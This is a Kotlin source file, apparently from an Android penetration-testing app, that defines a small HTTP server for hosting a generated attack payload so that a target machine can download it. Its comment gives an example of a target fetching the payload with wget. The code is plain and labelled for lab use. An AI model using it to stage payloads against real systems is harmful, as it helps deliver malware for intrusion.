package me.riasaat.msfcat.data

import java.io.IOException
import java.net.Inet4Address
import java.net.NetworkInterface
import java.net.ServerSocket
import java.net.Socket

/**
 * Minimal single-file HTTP/1.0 server used to *host* a generated payload so a lab target can
 * pull it (e.g. `wget http://<device-ip>:8080/<file>`). It serves one in-memory byte buffer
 * with an `attachment` disposition, regardless of the requested path. Intentionally tiny â€”
 * no routing, no concurrency guarantees beyond a sequential accept loop, lab use only.
 */
object PayloadHostServer {

    @Volatile private var serverSocket: ServerSocket? = null
    @Volatile private var worker: Thread? = null

    @Volatile private var payloadBytes: ByteArray = ByteArray(0)
    @Volatile private var fileName: String = "payload.bin"

    val isRunning: Boolean get() = serverSocket?.isClosed == false

    /** Start serving [data] as [name] on [port]. Returns true if the socket bound successfully. */
    @Synchronized
    fun start(data: ByteArray, name: String, port: Int): Boolean {
        stop()
        payloadBytes = data
        fileName = name
        return try {
            val ss = ServerSocket(port)
            serverSocket = ss
            worker = Thread { acceptLoop(ss) }.apply { isDaemon = true; start() }
            true
        } catch (e: IOException) {
            serverSocket = null
            false
        }
    }

    @Synchronized
    fun stop() {
        try { serverSocket?.close() } catch (_: Exception) {}
        serverSocket = null
        worker = null
    }

    private fun acceptLoop(ss: ServerSocket) {
        while (!ss.isClosed) {
            val sock = try { ss.accept() } catch (_: Exception) { break }
            try { serve(sock) } catch (_: Exception) { /* ignore per-connection errors */ }
        }
    }

    private fun serve(sock: Socket) {
        sock.use { s ->
            // Drain the request line + headers minimally so the client doesn't see a reset.
            val input = s.getInputStream()
            val buf = ByteArray(2048)
            try { input.read(buf) } catch (_: Exception) {}

            val data = payloadBytes
            val header = buildString {
                append("HTTP/1.0 200 OK\r\n")
                append("Content-Type: application/octet-stream\r\n")
                append("Content-Length: ${data.size}\r\n")
                append("Content-Disposition: attachment; filename=\"$fileName\"\r\n")
                append("Connection: close\r\n\r\n")
            }
            val out = s.getOutputStream()
            out.write(header.toByteArray(Charsets.US_ASCII))
            out.write(data)
            out.flush()
        }
    }

    /** Best-effort site-local IPv4 of the device (prefers AP / Wi-Fi interfaces). */
    fun localIpAddress(): String? {
        return try {
            NetworkInterface.getNetworkInterfaces().toList()
                .filter { it.isUp && !it.isLoopback }
                .flatMap { it.inetAddresses.toList() }
                .filterIsInstance<Inet4Address>()
                .firstOrNull { it.isSiteLocalAddress }
                ?.hostAddress
        } catch (e: Exception) {
            null
        }
    }
}

